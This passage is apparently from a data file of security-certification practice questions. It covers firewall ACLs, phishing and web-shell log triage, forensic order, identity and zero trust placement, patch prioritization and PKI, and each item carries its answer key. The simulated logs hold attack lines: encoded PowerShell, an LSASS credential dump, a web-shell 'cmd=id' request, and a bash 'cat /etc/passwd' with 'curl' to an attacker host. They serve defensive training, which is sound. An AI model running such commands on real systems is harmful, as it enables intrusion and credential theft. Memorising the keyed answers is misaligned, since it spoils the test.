    "scenario": "A manufacturing plant separates its IT network (172.18.10.0/24) from the operational technology (OT) DMZ (172.18.20.0/24) and the control network (172.18.30.0/24). Only the historian jump host (172.18.20.5) may pull Modbus data from controllers on 172.18.30.0/24:502. Engineering workstations (172.18.10.0/24) may reach the jump host over RDP (3389). No OT device may initiate a connection back into IT. Internet access from OT is prohibited. Configure the boundary ACL.",
    "rules": [
      {
        "id": "r1",
        "src": "172.18.20.5",
        "dst": "172.18.30.0/24",
        "port": "502",
        "proto": "TCP",
        "action": "Deny",
        "correct": "Allow",
        "locked": false,
        "description": "Historian jump host pulls Modbus telemetry"
      },
      {
        "id": "r2",
        "src": "172.18.10.0/24",
        "dst": "172.18.20.5",
        "port": "3389",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Allow",
        "locked": false,
        "description": "Engineering RDP to jump host"
      },
      {
        "id": "r3",
        "src": "172.18.30.0/24",
        "dst": "172.18.10.0/24",
        "port": "ANY",
        "proto": "ANY",
        "action": "Allow",
        "correct": "Deny",
        "locked": false,
        "description": "Control network to IT network"
      },
      {
        "id": "r4",
        "src": "172.18.30.0/24",
        "dst": "ANY",
        "port": "443",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Deny",
        "locked": false,
        "description": "Control network to the internet"
      },
      {
        "id": "r5",
        "src": "ANY",
        "dst": "172.18.30.0/24",
        "port": "ANY",
        "proto": "ANY",
        "action": "Allow",
        "correct": "Deny",
        "locked": false,
        "description": "Any other traffic into the control network"
      },
      {
        "id": "r6",
        "src": "172.18.20.5",
        "dst": "172.18.30.0/24",
        "port": "22",
        "proto": "TCP",
        "action": "Deny",
        "correct": "Deny",
        "locked": false,
        "description": "Jump host SSH to controllers"
      }
    ],
    "explanation": "OT security relies on uni-directional flows: the jump host initiates Modbus reads, engineering reaches only the jump host over RDP, and the control network never initiates sessions into IT or the internet. Modbus 502 is explicitly permitted only from the historian host, SSH to controllers stays denied, and the default deny protects the control network.",
    "reference": "Objective 3.2 — Enterprise Infrastructure Security"
  },
  {
    "id": "pbq016",
    "type": "pbq-log",
    "domain": "4.0",
    "obj": "4.2",
    "title": "Phishing and BEC Triage",
    "scenario": "The service desk escalated a finance user's report of a suspicious invoice email. Review the mail gateway and endpoint telemetry, then identify the attack type, the affected asset, the source, and the correct remediation.",
    "logs": [
      {
        "ts": "11:03:12",
        "level": "info",
        "msg": "MAIL: ACCEPT from mx.parcel-billing.example (198.18.4.77) to ap@corp.example subject='Overdue invoice #88421'"
      },
      {
        "ts": "11:03:12",
        "level": "warn",
        "msg": "MAIL: SPF softfail sender=198.18.4.77 helo=parcel-billing.example"
      },
      {
        "ts": "11:03:14",
        "level": "warn",
        "msg": "MAIL: DMARC fail (p=none) — message delivered to inbox per policy"
      },
      {
        "ts": "11:03:41",
        "level": "info",
        "msg": "PROXY: GET https://parcel-billing.example/invoice/88421.docm 200 84KB"
      },
      {
        "ts": "11:03:52",
        "level": "warn",
        "msg": "EDR: WINWORD.EXE spawned powershell.exe -enc SQBFAFgA... on FIN-WS-14"
      },
      {
        "ts": "11:03:58",
        "level": "crit",
        "msg": "EDR: Outbound TLS to 198.18.4.77:8443 from FIN-WS-14 — unsigned process"
      },
      {
        "ts": "11:04:05",
        "level": "crit",
        "msg": "EDR: Credential dumping API call — lsass.exe handle opened by powershell.exe"
      },
      {
        "ts": "11:04:19",
        "level": "info",
        "msg": "MAIL: message quarantined retroactively by admin"
      },
      {
        "ts": "11:04:30",
        "level": "ok",
        "msg": "EDR: FIN-WS-14 isolated from network by analyst"
      },
      {
        "ts": "11:04:44",
        "level": "info",
        "msg": "DNS QUERY: FIN-WS-14 -> 10.0.5.1 A update.corp.example (internal)"
      }
    ],
    "attackTypes": [
      "Phishing link to a macro-enabled document that runs a PowerShell payload",
      "Credential stuffing against the webmail portal",
      "Layer-4 SYN flood against the mail gateway",
      "Insider data exfiltration over USB",
      "Watering-hole compromise of the corporate intranet",
      "DNS cache poisoning of the internal resolver"
    ],
    "correctAttack": "Phishing link to a macro-enabled document that runs a PowerShell payload",
    "affectedAssets": [
      "FIN-WS-14 (Finance workstation)",
      "198.18.4.77 (External mail relay)",
      "10.0.5.1 (Internal DNS resolver)",
      "MAIL-GW-01 (Mail gateway)",
      "WEB-PROXY-02 (Forward proxy)"
    ],
    "correctAsset": "FIN-WS-14 (Finance workstation)",
    "attackerIP": "198.18.4.77",
    "remediations": [
      "Isolate the host, revoke the user's sessions and credentials, and block the sender domain",
      "Delete the email from the user's inbox only",
      "Restart the mail gateway",
      "Add the domain to the marketing blocklist",
      "Disable SPF for the corporate domain",
      "Reimage every workstation in the company"
    ],
    "correctRemediation": "Isolate the host, revoke the user's sessions and credentials, and block the sender domain",
    "explanation": "SPF softfail and DMARC failure plus a document that spawns encoded PowerShell is a macro/loader chain. The endpoint then contacts the same host that sent the mail and touches LSASS for credential dumping. Containment requires host isolation, credential and session revocation, and domain blocking. Deleting the message alone leaves the compromised endpoint and stolen credentials in play.",
    "reference": "Objective 2.5 — Malicious Activity Indicators"
  },
  {
    "id": "pbq017",
    "type": "pbq-sequence",
    "domain": "4.0",
    "obj": "4.9",
    "title": "Forensic Evidence Acquisition Order",
    "scenario": "An analyst must capture volatile and non-volatile evidence from a compromised workstation following the order of volatility. Arrange the steps from FIRST to LAST. One action is not a valid forensic acquisition step — place it in the Invalid Step zone.",
    "items": [
      {
        "id": "f0",
        "label": "Capture CPU registers, cache and running process memory",
        "correctPosition": 0
      },
      {
        "id": "f1",
        "label": "Dump RAM including network connections and loaded modules",
        "correctPosition": 1
      },
      {
        "id": "f2",
        "label": "Collect swap/pagefile and temporary files",
        "correctPosition": 2
      },
      {
        "id": "f3",
        "label": "Image the local disk with a write blocker and verify the hash",
        "correctPosition": 3
      },
      {
        "id": "f4",
        "label": "Export remote logs and SIEM artifacts, then document the chain of custody",
        "correctPosition": 4
      },
      {
        "id": "f5",
        "label": "Archive backups and offline media for long-term retention",
        "correctPosition": 5
      },
      {
        "id": "f6",
        "label": "Reboot the host first so the disk is in a clean state before imaging",
        "correctPosition": -1,
        "invalid": true
      }
    ],
    "explanation": "Order of volatility runs from registers and cache, to RAM, to swap and temporary files, to disk, to remote logs, and finally archival media. Rebooting destroys volatile evidence and is never a valid first step; it is one of the most common forensic mistakes.",
    "reference": "Objective 4.9 — Digital Forensics"
  },
  {
    "id": "pbq018",
    "type": "pbq-placement",
    "domain": "4.0",
    "obj": "4.6",
    "title": "Identity Architecture Component Placement",
    "scenario": "An organization is implementing centralized identity. Classify each control into the correct identity layer: Authentication, Authorization, Identity Governance or Directory Services. Two items do not belong in an identity architecture — place them in the Not Applicable / Remove zone.",
    "items": [
      {
        "id": "i-fido",
        "label": "FIDO2 hardware security keys",
        "icon": "lock",
        "correct": "authn"
      },
      {
        "id": "i-totp",
        "label": "TOTP authenticator application",
        "icon": "lock",
        "correct": "authn"
      },
      {
        "id": "i-rbac",
        "label": "Role-based access control assignments",
        "icon": "grid",
        "correct": "authz"
      },
      {
        "id": "i-abac",
        "label": "Attribute-based policy decisions (department, clearance)",
        "icon": "check",
        "correct": "authz"
      },
      {
        "id": "i-access",
        "label": "Quarterly access recertification campaign",
        "icon": "file",
        "correct": "gov"
      },
      {
        "id": "i-jml",
        "label": "Joiner-mover-leaver automated provisioning",
        "icon": "refresh",
        "correct": "gov"
      },
      {
        "id": "i-ldap",
        "label": "LDAP directory replica",
        "icon": "cloud",
        "correct": "dir"
      },
      {
        "id": "i-sso",
        "label": "SAML/OIDC single sign-on federation",
        "icon": "shield",
        "correct": "dir"
      },
      {
        "id": "i-dns",
        "label": "Public DNS zone for the marketing domain",
        "icon": "cloud",
        "correct": "na"
      },
      {
        "id": "i-badge",
        "label": "Physical access badge printer",
        "icon": "home",
        "correct": "na"
      }
    ],
    "zones": [
      {
        "id": "authn",
        "label": "Authentication",
        "desc": "Proves who the subject is"
      },
      {
        "id": "authz",
        "label": "Authorization",
        "desc": "Decides what the subject may do"
      },
      {
        "id": "gov",
        "label": "Identity Governance",
        "desc": "Lifecycle, review and attestation"
      },
      {
        "id": "dir",
        "label": "Directory / Federation",
        "desc": "Identity stores and trust"
      },
      {
        "id": "na",
        "label": "Not Applicable / Remove",
        "desc": "Not an identity architecture component"
      }
    ],
    "explanation": "Authentication factors (FIDO2, TOTP) prove identity. RBAC and ABAC evaluate permissions. Recertification and joiner-mover-leaver automation are governance processes that keep entitlements accurate over time. LDAP and federated SSO are the directory and trust layer. Public DNS and a badge printer are unrelated to logical identity architecture.",
    "reference": "Objective 4.6 — Identity and Access Management"
  },
  {
    "id": "pbq019",
    "type": "pbq-compliance",
    "domain": "5.0",
    "obj": "5.4",
    "title": "Audit Evidence Mapping",
    "scenario": "An external auditor requests evidence for several control objectives. Match each request to the artifact that BEST satisfies it. Each artifact may be used at most twice.",
    "pairs": [
      {
        "id": "a1",
        "scenario": "Evidence that terminated employees lose access within one business day.",
        "correct": "Deprovisioning tickets + IdP logs"
      },
      {
        "id": "a2",
        "scenario": "Evidence that privileged access is reviewed on a recurring basis.",
        "correct": "Access recertification reports"
      },
      {
        "id": "a3",
        "scenario": "Evidence that changes to production are authorized before deployment.",
        "correct": "CAB approvals + change tickets"
      },
      {
        "id": "a4",
        "scenario": "Evidence that vulnerabilities are remediated within SLA.",
        "correct": "Scan history + remediation records"
      },
      {
        "id": "a5",
        "scenario": "Evidence that backups are restorable.",
        "correct": "Restore test results"
      },
      {
        "id": "a6",
        "scenario": "Evidence that security awareness training is completed annually.",
        "correct": "LMS completion records"
      }
    ],
    "frameworks": [
      "Deprovisioning tickets + IdP logs",
      "Access recertification reports",
      "CAB approvals + change tickets",
      "Scan history + remediation records",
      "Restore test results",
      "LMS completion records",
      "Marketing spend report",
      "Firewall vendor invoice"
    ],
    "explanation": "Audit evidence must be specific, timestamped and reproducible. Deprovisioning tickets paired with identity provider logs prove timely removal; recertification reports prove access review; CAB approvals prove change authorization; scan history proves vulnerability SLA performance; restore tests prove backup recoverability; LMS records prove training completion. Invoices and marketing reports do not evidence security control operation.",
    "reference": "Objective 5.4 — Compliance and Privacy"
  },
  {
    "id": "pbq020",
    "type": "pbq-vulnscan",
    "domain": "4.0",
    "obj": "4.5",
    "title": "Web Application Finding Prioritization",
    "scenario": "A web application penetration test and scanner report are being triaged. Rank the top three findings for immediate remediation and assign remediation actions to the rest.",
    "findings": [
      {
        "id": "w1",
        "cve": "CVE-2021-44228",
        "cvss": 10.0,
        "asset": "Public API (Log4j)",
        "assetCrit": "High",
        "exploit": "Active",
        "system": "Log4Shell JNDI injection — RCE",
        "action": "",
        "correctAction": "Patch",
        "priority": 1
      },
      {
        "id": "w2",
        "cve": "CWE-89",
        "cvss": 9.1,
        "asset": "Customer portal login",
        "assetCrit": "High",
        "exploit": "Active",
        "system": "SQL injection in login parameter (confirmed blind)",
        "action": "",
        "correctAction": "Patch",
        "priority": 2
      },
      {
        "id": "w3",
        "cve": "CWE-306",
        "cvss": 8.8,
        "asset": "Admin API",
        "assetCrit": "High",
        "exploit": "PoC",
        "system": "Missing authentication on /admin/export endpoint",
        "action": "",
        "correctAction": "Patch",
        "priority": 3
      },
      {
        "id": "w4",
        "cve": "CWE-79",
        "cvss": 6.1,
        "asset": "Support form",
        "assetCrit": "Med",
        "exploit": "PoC",
        "system": "Stored XSS in ticket subject",
        "action": "",
        "correctAction": "Patch"
      },
      {
        "id": "w5",
        "cve": "CWE-16",
        "cvss": 3.7,
        "asset": "Legacy intranet wiki",
        "assetCrit": "Low",
        "exploit": "None",
        "system": "Directory listing enabled on static assets",
        "action": "",
        "correctAction": "Accept Risk"
      },
      {
        "id": "w6",
        "cve": "CWE-1021",
        "cvss": 4.3,
        "asset": "Third-party marketing iframe",
        "assetCrit": "Low",
        "exploit": "None",
        "system": "Clickjacking without frame-ancestors header",
        "action": "",
        "correctAction": "Compensating Control"
      }
    ],
    "prioritySlots": 3,
    "correctPriority": [
      "w1",
      "w2",
      "w3"
    ],
    "remediationOptions": [
      "Patch",
      "Compensating Control",
      "Accept Risk",
      "Isolate",
      "Decommission"
    ],
    "explanation": "Active exploitation of a public API RCE is the top priority, followed by confirmed SQL injection on a customer-facing login and an unauthenticated admin export endpoint. Stored XSS still requires a fix but does not expose the same blast radius. Directory listing on a low-value legacy wiki can be accepted with compensating monitoring, and clickjacking on a third-party iframe is mitigated with a response header or an isolation proxy.",
    "reference": "Objective 4.5 — Vulnerability Remediation"
  },
  {
    "id": "pbq021",
    "type": "pbq-crypto",
    "domain": "1.0",
    "obj": "1.4",
    "title": "PKI Certificate Lifecycle",
    "scenario": "A certificate authority is being stood up for internal services. Select the correct option at each stage of the certificate lifecycle.",
    "nodes": [
      {
        "id": "n1",
        "question": "Customer portal whose certificate must show the company's verified legal identity",
        "options": [
          "OV or EV certificate from a publicly trusted CA",
          "Certificate from the company's internal enterprise CA",
          "DV certificate from a publicly trusted CA, renewed yearly",
          "Self-signed certificate distributed to customers' browsers"
        ],
        "correct": "OV or EV certificate from a publicly trusted CA",
        "icon": "shield"
      },
      {
        "id": "n2",
        "question": "One certificate must cover www, api and mail on the same domain",
        "options": [
          "Subject alternative names listing each host",
          "Wildcard certificate for a different domain",
          "Separate self-signed certificate on each host",
          "Code-signing certificate for the web server"
        ],
        "correct": "Subject alternative names listing each host",
        "icon": "clock"
      },
      {
        "id": "n3",
        "question": "Revocation checking that avoids a full CRL download per client",
        "options": [
          "OCSP with stapling enabled",
          "Clients download the full CRL hourly",
          "OCSP queried by each client on every visit",
          "Delta CRLs downloaded by every client"
        ],
        "correct": "OCSP with stapling enabled",
        "icon": "check"
      },
      {
        "id": "n4",
        "question": "Private key protection on the issuing CA",
        "options": [
          "HSM-backed keys with an offline root and split-knowledge activation",
          "Encrypted key file on the CA server protected by a strong passphrase",
          "HSM on the issuing CA with the root CA left online",
          "Keys backed up to an encrypted share that administrators can access"
        ],
        "correct": "HSM-backed keys with an offline root and split-knowledge activation",
        "icon": "lock"
      },
      {
        "id": "n5",
        "question": "Response when a server private key is suspected compromised",
        "options": [
          "Revoke the certificate, reissue with a new key pair, and investigate",
          "Reissue the certificate with the same key and investigate",
          "Revoke the certificate and reinstall it once the server is rebuilt",
          "Shorten the certificate's remaining validity and monitor the server"
        ],
        "correct": "Revoke the certificate, reissue with a new key pair, and investigate",
        "icon": "alert"
      }
    ],
    "explanation": "Public portals require a publicly trusted certificate, and short-lived certificates with automated renewal reduce exposure. OCSP stapling removes the per-client CRL download and keeps revocation timely. CA private keys belong in an HSM with an offline root and split-knowledge activation. A suspected key compromise requires immediate revocation and reissuance with a new key pair.",
    "reference": "Objective 1.4 — Public Key Infrastructure"
  },
  {
    "id": "pbq022",
    "type": "pbq-firewall",
    "domain": "3.0",
    "obj": "3.1",
    "title": "Cloud Security Group Hardening",
    "scenario": "A cloud VPC hosts a bastion (10.0.1.10) and an application fleet (10.0.2.0/24). Administrators connect from the corporate range 198.51.100.0/24. The application must be reachable on 443 only from the load balancer subnet (10.0.0.0/24). Database port 3306 must be reachable only from the application fleet. Instance metadata (169.254.169.254) must not be reachable from the application fleet. Configure the security group rules.",
    "rules": [
      {
        "id": "r1",
        "src": "198.51.100.0/24",
        "dst": "10.0.1.10",
        "port": "22",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Allow",
        "locked": false,
        "description": "Admin SSH to bastion from corporate range"
      },
      {
        "id": "r2",
        "src": "10.0.0.0/24",
        "dst": "10.0.2.0/24",
        "port": "443",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Allow",
        "locked": false,
        "description": "Load balancer to application fleet"
      },
      {
        "id": "r3",
        "src": "10.0.2.0/24",
        "dst": "10.0.3.10",
        "port": "3306",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Allow",
        "locked": false,
        "description": "Application to database"
      },
      {
        "id": "r4",
        "src": "0.0.0.0/0",
        "dst": "10.0.1.10",
        "port": "22",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Deny",
        "locked": false,
        "description": "SSH from anywhere to bastion"
      },
      {
        "id": "r5",
        "src": "10.0.2.0/24",
        "dst": "169.254.169.254",
        "port": "80",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Deny",
        "locked": false,
        "description": "Application fleet to metadata service"
      },
      {
        "id": "r6",
        "src": "0.0.0.0/0",
        "dst": "10.0.2.0/24",
        "port": "ANY",
        "proto": "ANY",
        "action": "Allow",
        "correct": "Deny",
        "locked": false,
        "description": "Any other inbound to application fleet"
      }
    ],
    "explanation": "Bastion SSH is limited to the corporate CIDR, the application accepts 443 only from the load balancer subnet, and the database accepts 3306 only from the application fleet. Internet-wide SSH, application access to the instance metadata service, and any other inbound traffic are denied. Metadata access is a frequent SSRF escalation path, so it is blocked at the network layer.",
    "reference": "Objective 3.1 — Architecture Models"
  },
  {
    "id": "pbq023",
    "type": "pbq-log",
    "domain": "4.0",
    "obj": "4.2",
    "title": "Web Shell Discovery",
    "scenario": "A routine integrity check flagged unexpected files on a public web server. Correlate the web access log with the file-integrity and EDR events to classify the attack, identify the compromised host, the source address and the correct response.",
    "logs": [
      {
        "ts": "02:14:03",
        "level": "info",
        "msg": "HTTP: GET /uploads/thumb.php?cmd=id 200 from 203.0.113.77"
      },
      {
        "ts": "02:14:07",
        "level": "warn",
        "msg": "WAF: parameter 'cmd' matched command-injection signature — action=log"
      },
      {
        "ts": "02:14:22",
        "level": "crit",
        "msg": "FIM: new file /var/www/html/uploads/thumb.php sha256=9f2c… owner=www-data"
      },
      {
        "ts": "02:15:01",
        "level": "info",
        "msg": "HTTP: POST /uploads/thumb.php 200 from 203.0.113.77 bytes=1420"
      },
      {
        "ts": "02:15:33",
        "level": "crit",
        "msg": "EDR: www-data spawned /bin/bash — parent apache2"
      },
      {
        "ts": "02:16:10",
        "level": "crit",
        "msg": "EDR: /bin/bash executed 'cat /etc/passwd' and 'curl 203.0.113.77:9001'"
      },
      {
        "ts": "02:16:44",
        "level": "warn",
        "msg": "NET: outbound TCP 203.0.113.77:9001 established from WEB-01"
      },
      {
        "ts": "02:17:02",
        "level": "info",
        "msg": "HTTP: GET /index.html 200 from 10.0.6.20 (monitoring)"
      },
      {
        "ts": "02:17:40",
        "level": "ok",
        "msg": "SOC: WEB-01 removed from load balancer pool"
      },
      {
        "ts": "02:18:05",
        "level": "info",
        "msg": "DNS QUERY: WEB-01 -> 10.0.5.1 A updates.corp.example (internal)"
      }
    ],
    "attackTypes": [
      "Web shell upload enabling remote command execution",
      "SQL injection exfiltrating the customer database",
      "Cross-site request forgery against admin users",
      "Reflected XSS in the search page",
      "Slowloris denial of service",
      "Directory traversal of the backup volume"
    ],
    "correctAttack": "Web shell upload enabling remote command execution",
    "affectedAssets": [
      "WEB-01 (Public web server)",
      "203.0.113.77 (External attacker host)",
      "DB-02 (Customer database)",
      "10.0.6.20 (Monitoring host)",
      "10.0.5.1 (Internal DNS resolver)"
    ],
    "correctAsset": "WEB-01 (Public web server)",
    "attackerIP": "203.0.113.77",
    "remediations": [
      "Take WEB-01 out of service, preserve forensic images, and rebuild from a trusted baseline",
      "Simply delete thumb.php and keep the host in production",
      "Block port 80 on the load balancer permanently",
      "Rotate the TLS certificate only",
      "Restart Apache and monitor for 24 hours",
      "Disable the WAF signature for cmd"
    ],
    "correctRemediation": "Take WEB-01 out of service, preserve forensic images, and rebuild from a trusted baseline",
    "explanation": "A new PHP file in an upload directory, followed by www-data spawning a shell and reaching out to the same external address, confirms a web shell with command execution. Deleting the file does not evict an attacker who already has a foothold; the host must leave the pool, be imaged for evidence, and be rebuilt from a known-good baseline with credentials rotated.",
    "reference": "Objective 4.2 — Security Monitoring"
  },
  {
    "id": "pbq024",
    "type": "pbq-sequence",
    "domain": "1.0",
    "obj": "1.3",
    "title": "Change Management Workflow",
    "scenario": "A production database upgrade must follow the organization's formal change management process. Order the steps from FIRST to LAST. One step is not part of a controlled change process — place it in the Invalid Step zone.",
    "items": [
      {
        "id": "c0",
        "label": "Submit the request for change with scope, risk and affected configuration items",
        "correctPosition": 0
      },
      {
        "id": "c1",
        "label": "Perform impact analysis and identify dependencies and rollback requirements",
        "correctPosition": 1
      },
      {
        "id": "c2",
        "label": "Obtain approval from the change advisory board and record the decision",
        "correctPosition": 2
      },
      {
        "id": "c3",
        "label": "Test the change in a staging environment and document the backout plan",
        "correctPosition": 3
      },
      {
        "id": "c4",
        "label": "Schedule a maintenance window and implement the change",
        "correctPosition": 4
      },
      {
        "id": "c5",
        "label": "Verify the change, update the CMDB and conduct a post-implementation review",
        "correctPosition": 5
      },
      {
        "id": "c6",
        "label": "Apply the change directly to production to save time and document it afterwards",
        "correctPosition": -1,
        "invalid": true
      }
    ],
    "explanation": "Controlled change flows request → impact analysis → CAB approval → test with backout plan → scheduled implementation → verification and documentation. Making the change first and documenting it later defeats the purpose of change control and is the classic unauthorized-change failure.",
    "reference": "Objective 1.3 — Change Management"
  },
  {
    "id": "pbq025",
    "type": "pbq-placement",
    "domain": "1.0",
    "obj": "1.2",
    "title": "Zero Trust Control and Data Plane",
    "scenario": "A zero trust design review lists the components below. Place each one in the plane where it operates. Two items are not zero trust components; place them in the Not Applicable / Remove zone.",
    "items": [
      {
        "id": "z1",
        "label": "Policy engine that weighs identity, device and risk signals",
        "icon": "target",
        "correct": "control"
      },
      {
        "id": "z2",
        "label": "Policy administrator that issues or revokes the session",
        "icon": "target",
        "correct": "control"
      },
      {
        "id": "z3",
        "label": "Adaptive identity: step-up authentication when risk rises",
        "icon": "shield",
        "correct": "control"
      },
      {
        "id": "z4",
        "label": "Policy enforcement point in front of the application",
        "icon": "shield",
        "correct": "data"
      },
      {
        "id": "z5",
        "label": "Subject (user and device) requesting a resource",
        "icon": "grid",
        "correct": "data"
      },
      {
        "id": "z6",
        "label": "Implicit trust zone behind the enforcement point",
        "icon": "grid",
        "correct": "data"
      },
      {
        "id": "z7",
        "label": "Trusting every device on the office LAN by default",
        "icon": "file",
        "correct": "na"
      },
      {
        "id": "z8",
        "label": "A VPN that grants full network access after one login",
        "icon": "file",
        "correct": "na"
      }
    ],
    "zones": [
      {
        "id": "control",
        "label": "Control plane",
        "desc": "Decides whether access is allowed"
      },
      {
        "id": "data",
        "label": "Data plane",
        "desc": "Carries and enforces the access"
      },
      {
        "id": "na",
        "label": "Not Applicable / Remove",
        "desc": "Not part of a zero trust design"
      }
    ],
    "explanation": "In SY0-701 terms the control plane decides (policy engine, policy administrator, adaptive identity, policy-driven access) and the data plane enforces and carries traffic (subject/system, policy enforcement point, implicit trust zones). Location-based implicit trust and all-or-nothing VPN access are what zero trust replaces.",
    "reference": "Objective 1.2 - Zero trust: control plane and data plane"
  },
  {
    "id": "pbq026",
    "type": "pbq-compliance",
    "domain": "5.0",
    "obj": "5.1",
    "title": "Security Control Category Matching",
    "scenario": "A controls inventory is being categorized for a risk assessment. Match each scenario to the control category it primarily represents. Each category may be used at most twice.",
    "pairs": [
      {
        "id": "k1",
        "scenario": "An Acceptable Use Policy defines what employees may do with corporate systems.",
        "correct": "Managerial"
      },
      {
        "id": "k2",
        "scenario": "Guards verify badges at the data center entrance.",
        "correct": "Physical"
      },
      {
        "id": "k3",
        "scenario": "A SIEM correlates logs and alerts on failed logins.",
        "correct": "Detective"
      },
      {
        "id": "k4",
        "scenario": "EDR blocks a known malicious binary before execution.",
        "correct": "Preventive"
      },
      {
        "id": "k5",
        "scenario": "An incident playbook isolates a host and restores from backup after an infection.",
        "correct": "Corrective"
      },
      {
        "id": "k6",
        "scenario": "A legacy medical device cannot be patched, so it is placed behind a virtual patch appliance.",
        "correct": "Compensating"
      }
    ],
    "frameworks": [
      "Managerial",
      "Physical",
      "Detective",
      "Preventive",
      "Corrective",
      "Compensating",
      "Deterrent"
    ],
    "explanation": "Policies are managerial controls. Badge checks at a door are physical. Correlation and alerting is detective. Blocking execution is preventive. Isolation and restore is corrective. A virtual patch for an unpatchable device is a compensating control.",
    "reference": "Objective 5.1 — Security Governance"
  },
  {
    "id": "pbq027",
    "type": "pbq-vulnscan",
    "domain": "4.0",
    "obj": "4.3",
    "title": "Patch Window Prioritization",
    "scenario": "A monthly patch window can only address three findings. Rank the top three by risk, and assign remediation decisions to the remaining items.",
    "findings": [
      {
        "id": "p1",
        "cve": "CVE-2021-34527",
        "cvss": 8.8,
        "asset": "Print server (domain-joined)",
        "assetCrit": "High",
        "exploit": "Active",
        "system": "PrintNightmare — remote code execution as SYSTEM",
        "action": "",
        "correctAction": "Patch",
        "priority": 1
      },
      {
        "id": "p2",
        "cve": "CVE-2024-21412",
        "cvss": 8.1,
        "asset": "Workstation fleet (internet-exposed users)",
        "assetCrit": "High",
        "exploit": "Active",
        "system": "SmartScreen bypass delivered via phishing",
        "action": "",
        "correctAction": "Patch",
        "priority": 2
      },
      {
        "id": "p3",
        "cve": "CVE-2022-30190",
        "cvss": 7.8,
        "asset": "All Windows hosts",
        "assetCrit": "High",
        "exploit": "Active",
        "system": "Follina MSDT remote code execution via document",
        "action": "",
        "correctAction": "Patch",
        "priority": 3
      },
      {
        "id": "p4",
        "cve": "CVE-2021-26411",
        "cvss": 8.8,
        "asset": "Developer workstations",
        "assetCrit": "Med",
        "exploit": "PoC",
        "system": "Internet Explorer memory corruption",
        "action": "",
        "correctAction": "Patch"
      },
      {
        "id": "p5",
        "cve": "CVE-2015-1635",
        "cvss": 9.8,
        "asset": "Decommissioned IIS host (powered off)",
        "assetCrit": "Low",
        "exploit": "None",
        "system": "HTTP.sys remote code execution",
        "action": "",
        "correctAction": "Decommission"
      },
      {
        "id": "p6",
        "cve": "CVE-2018-13379",
        "cvss": 9.8,
        "asset": "Fortinet SSL VPN (behind compensating WAF)",
        "assetCrit": "Med",
        "exploit": "None",
        "system": "Path traversal credential disclosure",
        "action": "",
        "correctAction": "Compensating Control"
      }
    ],
    "prioritySlots": 3,
    "correctPriority": [
      "p1",
      "p2",
      "p3"
    ],
    "remediationOptions": [
      "Patch",
      "Compensating Control",
      "Accept Risk",
      "Isolate",
      "Decommission"
    ],
    "explanation": "Actively exploited findings on high-criticality, broadly reachable assets consume the patch window first: PrintNightmare on a domain-joined print server, an actively exploited SmartScreen bypass affecting the whole workstation fleet, and Follina across all Windows hosts. IE corruption on developer workstations still needs patching but is narrower. The powered-off decommissioned host should be retired from inventory, and the VPN appliance with a compensating WAF control remains monitored until the next firmware cycle.",
    "reference": "Objective 4.3 — Vulnerability Management"
  },
  {
    "id": "pbq028",
    "type": "pbq-crypto",
    "domain": "2.0",
    "obj": "2.4",
    "title": "Cryptographic Attack Mitigation",
    "scenario": "An application security review has identified weak cryptography across several systems. Select the correct mitigation at each node.",
    "nodes": [
      {
        "id": "n1",
        "question": "Users reuse short passwords and the hash dump was stolen",
        "options": [
          "Migrate to a salted key-stretching algorithm and enforce MFA",
          "Migrate from MD5 to unsalted SHA-256 and enforce MFA",
          "Encrypt the password column with AES-256 and rotate the key",
          "Force a password reset but keep the existing hashing scheme"
        ],
        "correct": "Migrate to a salted key-stretching algorithm and enforce MFA",
        "icon": "lock"
      },
      {
        "id": "n2",
        "question": "Legacy TLS stack still negotiates RC4 and 3DES",
        "options": [
          "Disable legacy ciphers and require TLS 1.2+ with AEAD suites",
          "Keep RC4 for older clients but prefer AES when offered",
          "Disable 3DES only and leave RC4 for compatibility",
          "Move the service behind a VPN and leave the ciphers unchanged"
        ],
        "correct": "Disable legacy ciphers and require TLS 1.2+ with AEAD suites",
        "icon": "shield"
      },
      {
        "id": "n3",
        "question": "Session tokens are predictable and never rotate",
        "options": [
          "Generate random tokens from a CSPRNG and rotate on privilege change",
          "Append a timestamp to each token and keep it for the session",
          "Hash the username to create the token and rotate it daily",
          "Encrypt the predictable token with AES before sending it"
        ],
        "correct": "Generate random tokens from a CSPRNG and rotate on privilege change",
        "icon": "check"
      },
      {
        "id": "n4",
        "question": "Data at rest is encrypted with a key committed to Git",
        "options": [
          "Rotate the key, move it to a KMS or HSM, and purge it from Git history",
          "Delete the key file in a new commit and keep using the key",
          "Move the repository to private visibility and keep the key",
          "Re-encrypt the data with a new key stored in the same repository"
        ],
        "correct": "Rotate the key, move it to a KMS or HSM, and purge it from Git history",
        "icon": "alert"
      },
      {
        "id": "n5",
        "question": "Signed software updates can be swapped by a MITM",
        "options": [
          "Verify signatures with a pinned public key before installing",
          "Download updates over HTTPS and trust the TLS connection",
          "Compare each file's hash with a value from the same mirror",
          "Accept updates only from mirrors that resolve in DNS"
        ],
        "correct": "Verify signatures with a pinned public key before installing",
        "icon": "file"
      }
    ],
    "explanation": "Password stores need memory-hard hashing with unique salts plus MFA to blunt reuse. Legacy ciphers must be disabled rather than wrapped. Session tokens require CSPRNG entropy and rotation. A leaked key must be rotated and moved into KMS/HSM custody, and Git history must be purged because the secret is already public. Update integrity requires signature verification with pinned keys, not transport security alone.",
    "reference": "Objective 2.4 — Cryptographic Attacks"
  },
  {
    "id": "pbq029",
    "type": "pbq-terminal",
    "domain": "4.0",
    "obj": "4.2",
    "title": "Linux Host Triage Terminal",
    "scenario": "You are handed a shell on a suspected compromised Linux web server. Review the captured terminal session, then answer each triage question.",
    "evidence": {
      "type": "terminal",
      "title": "SSH session — web01 (captured)",
      "lines": [
        {
          "ts": "02:31:02",
          "host": "web01",
          "user": "analyst",
          "cmd": "last -n 5",
          "out": [
            "analyst  pts/2        10.0.5.44        Thu Oct 22 02:30   still logged in",
            "deploy   pts/1        10.0.5.44        Wed Oct 21 18:02 - 18:40  (00:38)"
          ]
        },
        {
          "ts": "02:31:20",
          "host": "web01",
          "user": "analyst",
          "cmd": "ps -eo pid,ppid,user,cmd --sort=-%cpu | head -4",
          "out": [
            "  PID  PPID USER     CMD",
            " 4412  1201 www-data /usr/bin/php /var/www/html/uploads/thumb.php",
